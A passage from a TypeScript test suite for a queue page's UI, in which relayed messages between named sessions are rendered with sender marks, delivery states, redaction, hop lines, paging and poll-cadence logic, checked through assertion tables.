      assert.deepEqual({ lines, foot: flat(byClass(tree, "card-foot")[0] as RenderedNode), isPromised }, { lines: row.lines, foot: "Read-only. Redact text", isPromised: row.isPromised });
    });
  }

  test("a relay's sheet draws every (self-named) of its head and its From row as the one mark element, and its title and text label keep each name whole", () => {
    const queue = withList(buildQueue().queue, toMeadow());
    const tree = render("QueueSheetQ", { queue: { ...queue, sheet: getSheet(queue.groups, "412") } });
    const label = findNodes(tree, (node) => node.type === "p" && collectText(node).startsWith("What "));
    assert.deepEqual(
      { marks: getHeadMarksShape(tree), sender: getUnbrokenShape([...findNodes(tree, (node) => node.type === "h3"), ...label], "quartz"), recipient: getUnbrokenShape(findNodes(tree, (node) => node.type === "h3"), "meadow") },
      { marks: { classes: [SELF_MARK_CLASS], marks: 2, said: 2 }, sender: { said: 2, whole: 2 }, recipient: { said: 1, whole: 1 } },
    );
  });

  // a peer writes its own name → wherever the queue names the sender, a written name is marked as the sender's own
  const NAME_ROWS = [
    { name: "a name the sender gave itself is marked self-named", sender, shown: NAMED, plain: "quartz", cell: { who: "quartz", mark: "self" } },
    { name: "a sender that gave no name reads as its id prefix, unmarked", sender: withSenderKey({ ...sender, selfDeclaredName: null }), shown: "aca91592", plain: "aca91592", cell: { who: "aca91592", mark: null } },
  ];
  for (const row of NAME_ROWS) {
    test(`the sender in the row's name column, the sheet head, the sheet title, the From line, the text's label and the standing line: ${row.name}`, () => {
      const copies = toMeadow({}, { sender: row.sender });
      const sheet = getSheetShape(copies);
      const body = sheet.body.replace(/\s+/g, " ");
      assert.deepEqual(
        {
          cell: (({ who, mark }) => ({ who, mark }))(getRowShape(renderRow(copies))), head: sheet.head, title: sheet.title, from: body.includes(`From ${row.shown} · aca91592 · work`),
          label: body.includes(`What ${row.plain} wrote`), standing: body.includes(`${row.shown} sent this as its message, not yours.`),
        },
        { cell: row.cell, head: `Relay from ${row.shown} → to meadow`, title: `Message from ${row.plain} to meadow`, from: true, label: true, standing: true },
      );
    });
  }

  test("a relay's text on its sheet is one pre-wrap text node, whole and unparsed, under its label and the shown-as-sent cue", () => {
    const queue = withList(buildQueue().queue, toMeadow({ body: EVERY_BLOCK_FORM }));
    const [block] = byClass(render("QueueSheetQ", { queue: { ...queue, sheet: getSheet(queue.groups, "412") } }), "queue-sheet-body");
    assert.deepEqual(getAsSentTexts(block as RenderedNode), [EVERY_BLOCK_FORM]);
    assert.equal(findNodes(block as RenderedNode, (node) => node.props?.atom === "ProseText").length, 0);
    assert.ok(collectText(block as RenderedNode).replace(/\s+/g, " ").includes("What quartz wrote · shown as sent"));
  });

  test("a relay whose text addresses its declared document still lists it on the Documents line: the text as sent links none", () => {
    const queue = withList(buildQueue().queue, toMeadow({ body: "근거: clauded-docs/44099 의 응답 예시", linkedDocIds: [44099] }));
    const [block] = byClass(render("QueueSheetQ", { queue: { ...queue, sheet: getSheet(queue.groups, "412") } }), "queue-sheet-body");
    const links = findNodes(block as RenderedNode, (node) => node.type === "a").map((node) => [collectText(node), node.props.href]);
    assert.deepEqual(links, [["44099", "#clauded-docs?doc=44099"]]);
  });

  // spec §9.9 Part 3: the sheet keeps a relay after its row leaves — the copies it last had, its outcome read from the relay thread
  const RECIPIENT_IDS = [0, 1, 2].map((index) => `5e55a0${index}0-0000-4000-8000-000000000000`);
  const leftRows = [
    { name: "a relay whose row left keeps its sheet with every copy it last had", items: [buildItem({ id: 3 })], ids: [], expected: { kind: "left", id: 412, copies: [412, 413, 414] } },
    { name: "a relay whose row still stands stays its row's sheet", items: toThree(), ids: [], expected: { kind: "item", id: 412, copies: null } },
    { name: "a relay whose row left keeps its sheet while a recipient other than the first is ticked", items: [], ids: [RECIPIENT_IDS[2]], expected: { kind: "left", id: 412, copies: [412, 413, 414] } },
    { name: "a relay whose row left gives way to the list once neither end is ticked", items: [], ids: [SESSION_ID], expected: { kind: "none", id: null, copies: null } },
  ];
  for (const row of leftRows) {
    test(`the sheet's state: ${row.name}`, () => {
      const copies = toThree();
      const sheet = call<{ kind: string; id: number | null; copies?: Array<{ id: number }> }>("getSheetStateQ", call("getGroupsQ", row.items), "412", { item: copies[0], copies }, row.ids);
      assert.deepEqual({ kind: sheet.kind, id: sheet.id, copies: sheet.copies?.map((copy) => copy.id) ?? null }, row.expected);
    });
  }

  // spec §9.9 Part 4: a To line's state is the rail's, by id — a mark and a word; a recipient off the rail reads its copy's session, every exit Ended
  const rail = (overrides: Record<string, unknown>) => ({ id: RECIPIENT_IDS[0], sessionIdPrefix: "5e55a000", name: "meadow", state: "live", exitReason: null, isWaiting: true, isSelectable: true, ...overrides });
  const toLines = (copies: unknown[], rails: unknown[]) => byClass(render("RelayWhoQ", { sender, copies, rails }), "queue-relay-to");
  const stateRows = [
    { name: "live and listening on the rail reads Live by the live dot", rails: [rail({})], session: {}, state: ["is-live", "Live"] },
    { name: "live and not listening reads Next turn by the pause glyph", rails: [rail({ isWaiting: false })], session: {}, state: ["is-pause", "Next turn"] },
    { name: "not reachable reads Not reachable by the warn sign", rails: [rail({ state: "stale" })], session: {}, state: ["is-warn", "Not reachable"] },
    { name: "ended reads Ended by the hollow ring", rails: [rail({ state: "exited", exitReason: "ended" })], session: {}, state: ["is-ended", "Ended"] },
    { name: "replaced reads Replaced by the hollow ring", rails: [rail({ state: "exited", exitReason: "replaced", isSelectable: false })], session: {}, state: ["is-ended", "Replaced"] },
    { name: "off the rail its copy's session decides, an exit reading Ended", rails: [], session: { state: "exited", isWaiting: false }, state: ["is-ended", "Ended"] },
    { name: "the rail outranks the copy's session as read", rails: [rail({ isWaiting: false })], session: { state: "live", isWaiting: true }, state: ["is-pause", "Next turn"] },
  ];
  for (const row of stateRows) {
    test(`a To line's state: ${row.name}`, () => {
      const [copy] = toMeadow();
      const [line] = toLines([{ ...copy, session: { ...(copy!.session as object), ...row.session } }], row.rails);
      const marks = findNodes(line as RenderedNode, (node) => String(node.props?.className ?? "").startsWith("queue-state-mark"));
      const hidden = findNodes(line as RenderedNode, (node) => node.props?.["aria-hidden"] === "true" && findNodes(node, (inner) => inner === marks[0]).length > 0);
      assert.deepEqual(
        [marks.map((mark) => String(mark.props.className).split(" ")[1]), hidden.length > 0, collectText(line as RenderedNode).replace(/\s+/g, " ").trim().endsWith(row.state[1]!)],
        [[row.state[0]], true, true],
      );
    });
  }

  test("with several recipients each To line reads its state, then its own receipt, a lapsed copy Lapsed", () => {
    const copies = toThree().map((copy, index) => (index === 1 ? lapse(copy) : copy));
    const lines = toLines(copies, []).map((line) => collectText(line).replace(/\s+/g, " ").trim());
    assert.deepEqual(lines.map((line) => line.replace(/^.* · /, "")), ["Live ✓ Received", "Live ⚠ Lapsed", "Live Not yet"]);
  });

  const endedRows = [
    { name: "an ended recipient not yet reached shows it", session: { state: "exited" }, copy: {}, isShown: true },
    { name: "an ended recipient that received it shows none", session: { state: "exited" }, copy: { status: "delivered", deliveredAt: "2026-11-19T05:24:00.000Z" }, isShown: false },
    { name: "a live recipient not yet reached shows none", session: {}, copy: {}, isShown: false },
  ];
  for (const row of endedRows) {
    test(`the Ended line: ${row.name}`, () => {
      const [copy] = toMeadow(row.copy);
      const copies = [{ ...copy, session: { ...(copy!.session as object), ...row.session } }];
      const text = collectText(render("RelayBlockQ", { item: copies[0], copies, rails: [] }));
      assert.equal(text.includes("Ended recipients are not resumed for a relay; it may lapse."), row.isShown);
    });
  }

  // one short painted line keeps both names' self-named marks in view; spec §12.7's full sentence in its title and to a reader;
  // the parent's send on another day than this send → dated
  const hopSentence = `Hop 1 · sent after ${NAMED} received relay #398 from atrium (self-named) at 2026-11-18 12:00`;
  const hopRows = [
    {
      name: "a relay passed on paints its parent's relay id, sender and send time in one short line, the full sentence in its title and to a reader",
      facts: { hop: 1, parent: PARENT },
      lines: [{ shown: "Hop 1 · passed on from #398 · atrium (self-named) · 2026-11-18 12:00", title: hopSentence, spoken: hopSentence }],
    },
    { name: "a relay sent first has none", facts: {}, lines: [] },
    { name: "an answer at hop 0 has none, though it has a parent", facts: { parent: PARENT }, lines: [] },
  ];
  for (const row of hopRows) {
    test(`the hop line on a relay's sheet: ${row.name}`, () => {
      const copies = toMeadow({}, row.facts);
      const paragraphs = findNodes(render("RelayBlockQ", { item: copies[0], copies, rails: [] }), (node) => node.type === "p" && collectText(node).trim().startsWith("Hop"));
      const textOf = (node: RenderedNode, isPart: (part: RenderedNode) => boolean) => findNodes(node, isPart).map((part) => collectText(part).replace(/\s+/g, " ").trim()).join("");
      assert.deepEqual(paragraphs.map((node) => ({
        shown: textOf(node, (part) => part.props?.["aria-hidden"] === "true"),
        title: node.props.title,
        spoken: textOf(node, (part) => part.props?.className === "sr-only"),
      })), row.lines);
    });
  }

  test("a relay whose row left keeps a To line for every recipient it last had", () => {
    const copies = toThree();
    const queue = withList(buildQueue().queue, [buildItem({ id: 3 })]);
    const body = collectText(byClass(render("QueueSheetQ", { queue: { ...queue, sheet: { kind: "left", id: 412, item: copies[0], copies } } }), "queue-sheet-body")[0] as RenderedNode).replace(/\s+/g, " ");
    assert.deepEqual(["meadow", "atrium", "harbor"].map((name) => body.includes(`${name} · 5e55a0`)), [true, true, true]);
  });

  // a relay gone from the list has no place to step from → its arrows dim and a press steps nowhere
  test("a relay whose row left draws its step arrows aria-disabled and a press steps nowhere", () => {
    const copies = toThree();
    const { calls, queue } = buildQueue({ steps: { index: -1, count: 3, prevId: 5, nextId: 7 } });
    const left = { ...withList(queue, [buildItem({ id: 3 })]), sheet: { kind: "left", id: 412, item: copies[0], copies } };
    const [head] = byClass(render("QueueSheetQ", { queue: left }), "card-head");
    const arrows = findNodes(head as RenderedNode, (node) => node.type === "button" && / item$/.test(String(node.props["aria-label"])));
    for (const arrow of arrows) (arrow.props.onClick as (() => void) | undefined)?.();
    assert.deepEqual(
      [arrows.map((arrow) => [arrow.props["aria-label"], arrow.props["aria-disabled"], Boolean(arrow.props.disabled)]), getPlain(calls)],
      [[["Previous item", true, false], ["Next item", true, false]], []],
    );
  });

  // the fixture's times in KST: sent Nov 19 14:20, received 14:24 the same day, lapsed Nov 22 14:20
  const lapse = (copy: Record<string, unknown>) => ({ ...copy, status: "expired", relay: { ...(copy.relay as object), lapsedAt: "2026-11-22T05:20:00.000Z" } });
  const receive = (copy: Record<string, unknown>) => ({ ...copy, status: "delivered", deliveredAt: "2026-11-19T05:24:00.000Z" });
  const ended = (lapsed: number) => toThree().map((copy, index) => (index < lapsed ? lapse(copy) : receive(copy)));
  const REDACTION = { at: "2026-11-19T05:30:00.000Z", length: 1284 };
  const redacted = (copies: Array<Record<string, unknown>>) => copies.map((copy) => ({ ...copy, relay: { ...(copy.relay as object), redaction: REDACTION } }));
  const flatText = (node: RenderedNode) => collectText(node).replace(/\s+/g, " ").replace(/ \./g, ".").trim();

  // layout §2 → Foot: the note line, and the quiet Redact text at its end only while a copy holds its text
  const footRows = [
    { name: "on its way it is read-only", copies: toThree(), props: {}, note: "Read-only.", buttons: QUIET_REDACT },
    { name: "done and received reads how and when it ended", copies: [receive(toMeadow()[0]!)], props: { isDone: true }, note: "Received · Nov 19 14:24", buttons: QUIET_REDACT },
    { name: "done with some lapsed counts each, at the last copy's end", copies: ended(1), props: { isDone: true }, note: "2 received, 1 lapsed · Nov 22 14:20", buttons: QUIET_REDACT },
    { name: "done with every copy lapsed reads Lapsed", copies: ended(3), props: { isDone: true }, note: "Lapsed · Nov 22 14:20", buttons: QUIET_REDACT },
    { name: "redacted on its way keeps the note and offers nothing", copies: redacted(toMeadow()), props: {}, note: "Read-only.", buttons: [] },
    { name: "redacted and done keeps the end line and offers nothing", copies: redacted(ended(1)), props: { isDone: true }, note: "2 received, 1 lapsed · Nov 22 14:20", buttons: [] },
    { name: "a row that left the list says so and offers nothing", copies: toThree(), props: { hasLeft: true }, note: "ℹ This relay left the list.", buttons: [] },
  ];
  for (const row of footRows) {
    test(`a relay's foot: ${row.name}`, () => {
      const tree = render("RelayFootQ", { copies: row.copies, onReread: () => undefined, ...row.props });
      const [note] = findNodes(tree, (node) => node.props?.role === "status");
      const buttons = findNodes(tree, (node) => node.type === "button").map((node) => [collectText(node), node.props.className]);
      assert.deepEqual([flatText(note as RenderedNode), buttons], [row.note, row.buttons]);
    });
  }

  test("each To line carries its relay id after its session id, and once every copy ended its outcome and when, the lapse on another day dated", () => {
    const lines = byClass(render("RelayWhoQ", { sender, copies: ended(1), rails: [], isDone: true }), "queue-relay-to").map(flatText);
    assert.deepEqual(
      lines.map((line) => [line.match(/5e55a0\d0 #\d+/)?.[0], line.replace(/^.* · /, "")]),
      [["5e55a000 #412", "Live ⚠ Lapsed Nov 22 14:20"], ["5e55a010 #413", "Live ✓ Received 14:24"], ["5e55a020 #414", "Live ✓ Received 14:24"]],
    );
  });

  const dateRows = [
    { name: "one recipient reads its outcome and time", copies: [receive(toMeadow()[0]!)], date: "✓ Received 14:24 Sent 2026-11-19 14:20 KST" },
    { name: "several read how many of each", copies: ended(1), date: "2 received, 1 lapsed Sent 2026-11-19 14:20 KST" },
  ];
  for (const row of dateRows) {
    test(`a Done relay's date line: ${row.name}`, () => {
      const tree = renderSheet({ item: row.copies[0], copies: row.copies, queue: buildQueue().queue, isDone: true });
      assert.equal(flatText(byClass(tree, "queue-date-line")[0] as RenderedNode), row.date);
    });
  }

  test("a redacted relay's sheet paints the page's own line from the stored time and length in the text's place, under its label with no shown-as-sent cue, its documents line kept", () => {
    const copies = redacted(toMeadow({ body: "[relay text redacted by the owner]", linkedDocIds: [44099] }));
    const body = flatText(byClass(renderSheet({ item: copies[0], copies, queue: buildQueue().queue }), "queue-sheet-body")[0] as RenderedNode);
    assert.deepEqual(
      [body.includes("Text redacted 2026-11-19 14:30 KST · it was 1,284 characters long"), body.includes("relay text redacted by the owner"), body.includes("Documents: 44099"), / wrote/.test(body), body.includes("shown as sent")],
      [true, false, true, true, false],
    );
  });

  test("a send with one copy still holding its text keeps that text on its sheet and its Redact text", () => {
    const [gone, kept] = toThree();
    const copies = [...redacted([{ ...gone!, body: "[relay text redacted by the owner]" }]), kept!];
    const tree = renderSheet({ item: copies[0], copies, queue: buildQueue().queue });
    assert.deepEqual([getAsSentTexts(tree), buttonLabelled(tree, "Redact text").length], [[BODY], 1]);
  });

  // layout §6 → Trust: whatever its state, a relay's sheet says whose word it is and that the queue has no login; nothing on it sends
  const trustRows = [
    { name: "on its way", copies: toThree(), isDone: false },
    { name: "done", copies: ended(1), isDone: true },
    { name: "redacted", copies: redacted(ended(1)), isDone: true },
  ];
  for (const row of trustRows) {
    test(`a relay's sheet carries the standing line and the no-login sentence, and no field or ink button: ${row.name}`, () => {
      const tree = renderSheet({ item: row.copies[0], copies: row.copies, queue: buildQueue().queue, isDone: row.isDone });
      const text = flatText(tree);
      assert.deepEqual(
        [text.includes(`${NAMED} sent this as its message, not yours. It carries none of your authority.`), text.includes("No login: any local process can send as any session, or redact."), getSendControls(tree)],
        [true, true, 0],
      );
    });
  }
});

// a field, a box, or an ink button: what a sheet would send with
const getSendControls = (tree: RenderedNode) => findNodes(tree, (node) => ["textarea", "input"].includes(String(node.type)) || String(node.props?.className ?? "").split(" ").includes("primary")).length;

describe("selection", () => {
  const groups = call("getGroupsQ", [buildItem({ id: 5, kind: "report" }), buildItem({ id: 3 }), buildItem({ id: 8, kind: "message", status: "delivered", sendId: "s", session: buildSession({ id: "b2" }) }), buildItem({ id: 7, kind: "message", status: "delivered", sendId: "s" })]);
  const rows = [
    { name: "a loaded item named in the hash opens on the sheet", hashId: "5", expected: 5 },
    { name: "an order named in the hash opens nothing, since an order has no sheet", hashId: "8", expected: null },
    { name: "an item the list does not hold opens nothing", hashId: "99", expected: null },
    { name: "no item in the hash opens nothing, so the pane is the list", hashId: "", expected: null },
  ];
  for (const row of rows) test(row.name, () => assert.equal(call("getSelectedIdQ", groups, row.hashId), row.expected));

  // the neighbours are the list's rows that open on a sheet, in list order; an order's row is stepped over
  const stepItems = [buildItem({ id: 3 }), buildItem({ id: 5, kind: "report" }), buildItem({ id: 9, kind: "message", status: "answered", sendId: "s" }), buildItem({ id: 11, status: "answered", answer: { code: "R1", text: null } })];
  const stepRows = [
    { name: "the first sheet row has no previous", id: 3, lastIndex: -1, expected: { index: 0, count: 3, prevId: null, nextId: 5 } },
    { name: "stepping passes over an order's row both ways", id: 5, lastIndex: -1, expected: { index: 1, count: 3, prevId: 3, nextId: 11 } },
    { name: "the last sheet row has no next", id: 11, lastIndex: -1, expected: { index: 2, count: 3, prevId: 5, nextId: null } },
    { name: "an item gone from the list steps to the rows that stood beside it", id: 4, lastIndex: 1, expected: { index: -1, count: 3, prevId: 3, nextId: 5 } },
  ];
  for (const row of stepRows) test(`stepping: ${row.name}`, () => assert.deepEqual(call("getStepsQ", call("getGroupsQ", stepItems), row.id, row.lastIndex), row.expected));

  const presses = [
    { name: "an order to a session shows its entry in Orders", item: { kind: "message", status: "answered", sendId: "s" }, opens: 1 },
    { name: "an order written on a report shows its entry in Orders", item: { kind: "report", status: "answered", answer: { code: null, text: "ship it" } }, opens: 1 },
    { name: "an answered decision opens on the sheet", item: { status: "answered", answer: { code: "R1", text: null } }, opens: 0 },
    { name: "an open decision opens on the sheet", item: {}, opens: 0 },
  ];
  for (const row of presses) {
    test(`pressing a list row: ${row.name}`, () => {
      const calls: string[] = [];
      const listed = call<Array<{ rows: unknown[] }>>("getGroupsQ", [buildItem({ id: 7, ...row.item })]).flatMap((group) => group.rows)[0];
      const tree = render("QueueRowQ", { row: listed, isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false }, onSelect: () => calls.push("select"), onOrder: () => calls.push("order") });
      const [option] = findNodes(tree, (node) => node.props?.role === "option");
      (option?.props.onClick as () => void)();
      assert.deepEqual(calls, [row.opens ? "order" : "select"]);
    });
  }

  // spec §9.2 → Showing one order: the ticks only grow, by the order's session, when they leave every recipient out; nothing ticked shows every order
  const items = [buildItem({ id: 8, kind: "message", status: "answered", sendId: "s", session: buildSession({ id: "b2" }) }), buildItem({ id: 7, kind: "message", status: "delivered", sendId: "s" }), buildItem({ id: 9, kind: "message", status: "answered", sendId: "t", session: buildSession({ id: "c3" }) })];
  const shows = [
    { name: "nothing ticked stays so: the thread already holds every order", ids: [], copyId: 8, expected: [] },
    { name: "a ticked recipient keeps the ticks as they are", ids: ["c3", SESSION_ID], copyId: 8, expected: ["c3", SESSION_ID] },
    { name: "ticks that leave the order out gain the shown copy's session", ids: ["c3"], copyId: 8, expected: ["c3", "b2"] },
  ];
  for (const row of shows) test(`showing an order's entry: ${row.name}`, () => assert.deepEqual(call("getShowTicksQ", row.ids, items, row.copyId), row.expected));

  test("the thread entry an opened order aims at is the one holding any of its copies; one not loaded → none", () => {
    const entries = call<unknown[]>("getThreadEntriesQ", [buildItem({ id: 8, kind: "message", status: "answered", sendId: "s" }), buildItem({ id: 7, kind: "message", status: "answered", sendId: "s" })]);
    assert.deepEqual([call("getAimedEntryIdQ", entries, 8), call("getAimedEntryIdQ", entries, 40)], [7, null]);
  });
});

describe("what the sheet shows", () => {
  const held = buildItem({ id: 3 });
  const arrived = buildItem({ id: 2 });
  const answered = buildItem({ id: 3, status: "answered", answeredAt: "2026-11-12T12:20:00.000Z" });
  const rows = [
    { name: "an open item on the sheet that the read no longer holds stays on it as left the queue", items: [arrived], hashId: "3", expected: { kind: "left", id: 3 } },
    { name: "an opened item that is answered elsewhere stays on the sheet as left the queue", items: [arrived, answered], hashId: "3", expected: { kind: "left", id: 3 } },
    { name: "a held item still open keeps the sheet when a new row arrives before it", items: [arrived, held], hashId: "3", expected: { kind: "item", id: 3 } },
    { name: "a row the owner opened replaces the held item", items: [arrived], hashId: "2", expected: { kind: "item", id: 2 } },
    { name: "nothing in the hash leaves the held item off the sheet", items: [arrived, held], hashId: "", expected: { kind: "none", id: null } },
    // spec §4.3: the ticks change → the sheet gives way to the list once its item's session falls out of scope, never to the left-the-queue line
    { name: "a held item whose session the ticks leave out gives way to the list", items: [arrived], hashId: "3", ids: ["b2"], expected: { kind: "none", id: null } },
    { name: "a held item whose session stays ticked keeps the sheet", items: [arrived, held], hashId: "3", ids: [SESSION_ID], expected: { kind: "item", id: 3 } },
  ];
  for (const row of rows) {
    test(row.name, () => {
      const sheet = call<{ kind: string; id: number }>("getSheetStateQ", call("getGroupsQ", row.items), row.hashId, { item: held, copies: [held] }, row.ids ?? []);
      assert.deepEqual({ kind: sheet.kind, id: sheet.id }, row.expected);
    });
  }

  test("an item that left the queue keeps its sheet, its foot one line and no composer", () => {
    const { queue } = buildQueue();
    const tree = render("QueueSheetQ", { queue: { ...withList(queue, [arrived]), sheet: { kind: "left", id: 3, item: held } } });
    const [foot] = byClass(tree, "card-foot");
    const [head] = findNodes(tree, (node) => node.type === "h2");
    assert.equal(collectText(head as RenderedNode).includes("Decision"), true, "the held item's letterhead");
    assert.equal(collectText(foot).replace(/\s+/g, " ").trim(), "ℹ This item left the queue.");
    assert.equal(findNodes(foot, (node) => node.type === "button" || node.type === "textarea").length, 0);
  });

  // the refused answer re-reads the list → the item leaves as the refusal lands, so the left foot still says why nothing was answered
  test("an item that left the queue as the owner's answer was refused keeps the refusal under its left line", () => {
    const message = "Not answered: the monitor withdrew this item because its request is gone. Nothing was approved.";
    const { queue } = buildQueue({ busy: getRefusedBusy(3, message) });
    const tree = render("QueueSheetQ", { queue: { ...withList(queue, [arrived]), sheet: { kind: "left", id: 3, item: held } } });
    const [foot] = byClass(tree, "card-foot");
    const alerts = findNodes(foot, (node) => node.type === "p" && node.props?.role === "alert");
    assert.deepEqual([collectText(foot).replace(/\s+/g, " ").trim(), alerts.length], [`ℹ This item left the queue. ✕ ${message}`, 1]);
  });

  test("with no row opened yet, the first row holds the list's one tab stop and no row is current", () => {
    const queue = withList(buildQueue().queue, [answered, buildItem({ id: 9, kind: "message", status: "answered", sendId: "s-9" })]);
    const list = render("QueueListQ", { queue: { ...queue, selectedId: null } });
    const options = findNodes(list, (node) => node.props?.role === "option");
    assert.deepEqual([options.map((node) => node.props.tabIndex), options.map((node) => node.props["aria-selected"])], [[0, -1], [false, false]]);
  });

  test("with no item opened the sheet renders nothing", () => {
    const queue = withList(buildQueue().queue, [answered]);
    const tree = render("QueueSheetQ", { queue: { ...queue, sheet: { kind: "none", id: null } } });
    assert.deepEqual([byClass(tree, "queue-sheet").length, findNodes(tree, (node) => node.type === "h2").length], [0, 0]);
  });
});

describe("after the owner acts on the last open item", () => {
  const act = async (action: "answerItem" | "later") => {
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async () => ({ status: 200, json: async () => ({ ok: true }) }),
    })) as ScreenModule;
    const selected: unknown[] = [];
    const actions = (module.useQueueActionsQ as (deps: unknown) => Record<string, (id: number, body?: unknown) => Promise<void>>)({
      groups: call("getGroupsQ", [buildItem({ id: 1 }), buildItem({ id: 2, status: "answered" })]),
      setList: () => undefined,
      setDrafts: () => undefined,
      setStatus: () => undefined,
      openItem: (id: unknown) => selected.push(id),
      closeSheet: () => selected.push("list"),
      reload: () => undefined,
    });
    await actions[action]!(1, { code: "R1" });
    return selected;
  };

  test("an answer with nothing left open returns the list", async () => assert.deepEqual(await act("answerItem"), ["list"]));
  test("a later keeps the item selected, since it is still open", async () => assert.deepEqual(await act("later"), []));
});

describe("Show more", () => {
  test("Show more is the quiet small load-more button every screen uses", () => {
    const [button] = buttonLabelled(render("ShowMoreQ", { count: 100, isBusy: false, onMore: () => undefined }), "Show more");
    assert.equal(button?.props.className, "btn ghost sm");
  });

  // spec §12.5 in progress: the rest look, the -ing label, focus kept (no disabled), and a press reads nothing more
  const loads = [
    { name: "Show more", render: "ShowMoreQ", props: (onPress: () => void) => ({ count: 100, isBusy: true, onMore: onPress }) },
    { name: "Show earlier", render: "ShowEarlierQ", props: (onPress: () => void) => ({ isBusy: true, onShow: onPress }) },
  ];
  for (const row of loads) {
    test(`${row.name} in progress reads Loading…, stays focusable and starts no second read`, () => {
      let presses = 0;
      const [button] = buttonLabelled(render(row.render, row.props(() => { presses += 1; })), "Loading…");
      (button?.props.onClick as (() => void) | undefined)?.();
      assert.deepEqual([button?.props["aria-busy"], button?.props.disabled, presses], [true, undefined, 0]);
    });
  }

  test("the next page after the cursor joins the loaded list in queue order", async () => {
    const urls: string[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async (url: string) => {
        urls.push(url);
        return { status: 200, json: async () => ({ items: [buildItem({ id: 3 })], nextCursor: null }) };
      },
    })) as ScreenModule;
    let list: Record<string, unknown> = { status: "ready", data: { items: [buildItem({ id: 1 }), buildItem({ id: 2 })], nextCursor: 12 } };
    const setList = (next: unknown) => {
      list = typeof next === "function" ? (next as (prev: unknown) => Record<string, unknown>)(list) : (next as Record<string, unknown>);
    };
    await (module.getMoreQ as (deps: unknown) => Promise<void>)({ list, setList });
    const data = getPlain(list.data) as { items: Array<{ id: number }>; nextCursor: number | null };
    assert.match(urls[0] ?? "", /[?&]after=12(&|$)/);
    assert.deepEqual(data.items.map((item) => item.id), [1, 2, 3]);
    assert.equal(data.nextCursor, null);
  });
});

describe("list read", () => {
  const read = async (status: number, body: unknown) => {
    const module = (await loadScreenModule(QUEUE_SRC, {
      window: { UI: uiStub() },
      fetch: async () => ({ status, json: async () => body }),
    })) as ScreenModule;
    let list: Record<string, unknown> = { status: "idle", data: null, error: null };
    const setList = (next: unknown) => {
      list = typeof next === "function" ? (next as (prev: unknown) => Record<string, unknown>)(list) : (next as Record<string, unknown>);
    };
    await (module.getListQ as (deps: unknown) => Promise<void>)({ setList });
    return list;
  };

  test("an answer carrying the item list is ready", async () => {
    assert.equal((await read(200, { items: [], nextCursor: null })).status, "ready");
  });

  test("a 2xx answer without an item list is a read failure, never a list to render", async () => {
    const list = await read(200, { rows: [] });
    assert.equal(list.status, "error");
    assert.equal(list.data, null);
  });

  // no sign-in state to hand a refusal to → every refused read is a failure with Retry
  const refusals = [
    { name: "a 503 database outage is a read failure with Retry", status: 503, body: { error: "database_unavailable" }, expected: "error" },
    { name: "a 503 with any other code is a read failure with Retry", status: 503, body: { error: "not_provisioned" }, expected: "error" },
    { name: "a 401 is a read failure with Retry", status: 401, body: { error: "unauthorized" }, expected: "error" },
  ];
  for (const row of refusals) test(row.name, async () => assert.equal((await read(row.status, row.body)).status, row.expected));
});

describe("the page re-reads itself", () => {
  const cadence = [
    { name: "a good read keeps the 15 s step", fails: 0, expected: 15_000 },
    { name: "two failed reads in a row keep the 15 s step", fails: 2, expected: 15_000 },
    { name: "three failed reads in a row slow it to 60 s", fails: 3, expected: 60_000 },
    { name: "more failed reads stay at 60 s", fails: 7, expected: 60_000 },
  ];
  for (const row of cadence) test(`cadence: ${row.name}`, () => assert.equal(call("getPollDelayQ", row.fails), row.expected));

  // the server takes up to 200 per read → a list extended by Show more is read whole up to that cap
  const limits = [
    { name: "a first page reads the page size", loaded: 0, expected: 100 },
    { name: "a list extended by Show more reads every loaded row", loaded: 150, expected: 150 },
    { name: "a list past the server's cap reads the cap", loaded: 350, expected: 200 },
  ];
  for (const row of limits) test(`read size: ${row.name}`, () => assert.equal(call("getReadLimitQ", row.loaded, ...vm.runInContext("[LIST_Q.LIMIT, LIST_Q.MAX]", screen)), row.expected));

  const merge = (prevItems: unknown[] | null, answerItems: unknown[], nextCursor: number | null = null, prevCursor: number | null = null) =>
    call<{ data: { items: Array<{ id: number; status: string }>; nextCursor: number | null }; arrived: Array<{ id: number }>; turned: Array<{ id: number }> }>(
      "getMergedDataQ", prevItems === null ? null : { items: prevItems, nextCursor: prevCursor }, { items: answerItems, nextCursor });

  test("a known row takes the read's state, a gone row leaves, and a new decision or report arrives", () => {
    const { data, arrived } = merge(
      [buildItem({ id: 1 }), buildItem({ id: 2 })],
      [buildItem({ id: 1, status: "answered" }), buildItem({ id: 3, kind: "report" }), buildItem({ id: 4 })],
    );
    assert.deepEqual(data.items.map((item) => [item.id, item.status]), [[1, "answered"], [3, "open"], [4, "open"]]);
    assert.deepEqual(arrived.map((item) => item.id), [3, 4]);
  });

  test("the owner's own new order and the first read of the page are no arrivals", () => {
    assert.deepEqual(merge([buildItem({ id: 1 })], [buildItem({ id: 1 }), buildItem({ id: 5, kind: "message", status: "answered" })]).arrived, []);
    assert.deepEqual(merge(null, [buildItem({ id: 1 })]).arrived, []);
  });

  test("rows loaded past the read's last position stay, with their cursor, until a read reaches them", () => {
    const loaded = [buildItem({ id: 1, queuePosition: 1 }), buildItem({ id: 2, queuePosition: 2 }), buildItem({ id: 9, queuePosition: 9 })];
    const { data } = merge(loaded, [buildItem({ id: 1, queuePosition: 1 }), buildItem({ id: 3, queuePosition: 3 })], 3, 9);
    assert.deepEqual(data.items.map((item) => item.id), [1, 3, 9]);
    assert.equal(data.nextCursor, 9);
  });

  const readOnce = async (list: Record<string, unknown>, status: number, body: unknown) => {
    const module = (await loadScreenModule(QUEUE_SRC, { window: { UI: uiStub() }, fetch: async () => ({ status, json: async () => body }) })) as ScreenModule;
    let current = list;
    const setList = (next: unknown) => {
      current = typeof next === "function" ? (next as (prev: unknown) => Record<string, unknown>)(current) : (next as Record<string, unknown>);
    };
    const result = await (module.getListQ as (deps: unknown) => Promise<{ isGood: boolean; arrived: Array<{ id: number }> }>)({ setList, getList: () => current });
    return { list: getPlain(current) as Record<string, unknown> & { data: { items: Array<{ id: number }> } | null; newIds: number[] }, result: getPlain(result) };
  };
  const loadedList = (overrides: Record<string, unknown> = {}) =>
    ({ status: "ready", data: { items: [buildItem({ id: 1 })], nextCursor: null }, error: null, readAt: "2026-11-13T03:10:00.000Z", newIds: [], ...overrides });

  test("a failed read with rows loaded keeps every row and its last read time, and says the read failed", async () => {
